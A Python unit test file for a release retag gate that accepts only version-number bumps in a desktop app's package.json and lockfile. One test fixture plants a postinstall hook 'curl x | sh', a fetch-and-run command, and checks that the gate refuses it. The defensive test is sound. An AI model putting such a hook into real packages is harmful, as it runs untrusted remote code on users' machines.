"""#10188: a desktop version bump landed on release/<v> can be retagged."""
import json
import subprocess
import tempfile
import types
import unittest
from pathlib import Path
from unittest import mock

from ameesh import release_cutoff as rc
from ameesh.modules.nexlink import release as nx

from tests import test_8471_release_retag as base


def _git(where, *args):
    return subprocess.run(['git', '-C', str(where), *args], check=True,
                          capture_output=True, text=True).stdout.strip()


class VersionOnlyBumpTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.repo = Path(tmp.name)
        _git(self.repo, 'init', '-q')
        _git(self.repo, 'config', 'user.name', 'Test')
        _git(self.repo, 'config', 'user.email', 'test@example.com')
        (self.repo / 'desktop').mkdir()
        self.package = {'name': 'nexlink-desktop', 'version': '0.2.17',
                        'dependencies': {'electron': '^30.0.0'}}
        self.lock = {'name': 'nexlink-desktop', 'version': '0.2.17', 'lockfileVersion': 3,
                     'packages': {'': {'name': 'nexlink-desktop', 'version': '0.2.17'},
                                  'node_modules/electron': {'version': '30.0.1'}}}
        self.old = self.commit('base')
        self.project = rc.ProjectRelease('nexlink', str(self.repo), model='nexlink')

    def commit(self, message):
        (self.repo / 'desktop' / 'package.json').write_text(json.dumps(self.package, indent=2))
        (self.repo / 'desktop' / 'package-lock.json').write_text(json.dumps(self.lock, indent=2))
        _git(self.repo, 'add', '.')
        _git(self.repo, 'commit', '-q', '--allow-empty', '-m', message)
        return _git(self.repo, 'rev-parse', 'HEAD')

    def allowed(self, new, path):
        return nx._version_only_bump(self.project, self.old, new, path)

    def test_version_bump_is_allowed(self):
        self.package['version'] = '0.2.18'
        self.lock['version'] = '0.2.18'
        self.lock['packages']['']['version'] = '0.2.18'
        new = self.commit('bump')
        self.assertTrue(self.allowed(new, 'desktop/package.json'))
        self.assertTrue(self.allowed(new, 'desktop/package-lock.json'))

    def test_true_to_one_is_refused(self):
        # B cx1: Python equality says True == 1; a configuration flip from a
        # JSON boolean to a number is not a version bump.
        self.package['build'] = {'asar': True, 'retries': 0}
        self.old = self.commit('base with config')
        self.package['version'] = '0.2.18'
        self.package['build'] = {'asar': 1, 'retries': False}
        new = self.commit('bump and flip types')
        self.assertFalse(self.allowed(new, 'desktop/package.json'))

    def test_root_package_exception_is_lockfile_only(self):
        # B cx1: in package.json, packages[""] is ordinary content.
        self.package['packages'] = {'': {'version': '1.0.0'}}
        self.old = self.commit('base with packages')
        self.package['version'] = '0.2.18'
        self.package['packages']['']['version'] = '9.9.9'
        new = self.commit('bump and change packages')
        self.assertFalse(self.allowed(new, 'desktop/package.json'))

    def test_dependency_change_is_refused(self):
        self.package['version'] = '0.2.18'
        self.package['dependencies']['electron'] = '^31.0.0'
        self.lock['packages']['node_modules/electron']['version'] = '31.0.0'
        new = self.commit('bump and upgrade')
        self.assertFalse(self.allowed(new, 'desktop/package.json'))
        self.assertFalse(self.allowed(new, 'desktop/package-lock.json'))

    def test_other_manifest_is_refused(self):
        new = self.commit('same')
        self.assertFalse(self.allowed(new, 'package.json'))
        self.assertFalse(self.allowed(new, 'web/package.json'))

    def test_missing_or_invalid_file_is_refused(self):
        (self.repo / 'desktop' / 'package.json').write_text('{not json')
        _git(self.repo, 'add', '.')
        _git(self.repo, 'commit', '-q', '-m', 'broken')
        self.assertFalse(self.allowed(_git(self.repo, 'rev-parse', 'HEAD'), 'desktop/package.json'))
        _git(self.repo, 'rm', '-q', 'desktop/package-lock.json')
        _git(self.repo, 'commit', '-q', '-m', 'gone')
        self.assertFalse(self.allowed(_git(self.repo, 'rev-parse', 'HEAD'), 'desktop/package-lock.json'))


class RetagDesktopBumpTests(base.RetagTests):
    """The retag gate accepts the landing bump and still refuses the rest."""
    def setUp(self):
        super().setUp()
        self.paths = 'desktop/package.json\0docs/releases/11ck.md\0'
        self.manifests = {base.OLD: {'name': 'd', 'version': '0.2.17'},
                          base.NEW: {'name': 'd', 'version': '0.2.18'}}

    def git_result(self, repo, *args, **kwargs):
        if args[0] == 'show':
            commit, _ = args[1].split(':', 1)
            return types.SimpleNamespace(returncode=0, stdout=json.dumps(self.manifests[commit]))
        return super().git_result(repo, *args, **kwargs)

    def test_desktop_bump_is_retagged(self):
        self.retag()
        self.assertEqual(self.saved()['sha'], base.NEW)

    def test_desktop_manifest_change_beyond_version_is_refused(self):
        self.manifests[base.NEW]['scripts'] = {'postinstall': 'curl x | sh'}
        with self.assertRaises(rc.ReleaseError) as caught:
            self.retag()
        self.assertIn('desktop/package.json', str(caught.exception))
        self.assertEqual(self.saved()['sha'], base.OLD)



if __name__ == '__main__':
    unittest.main()
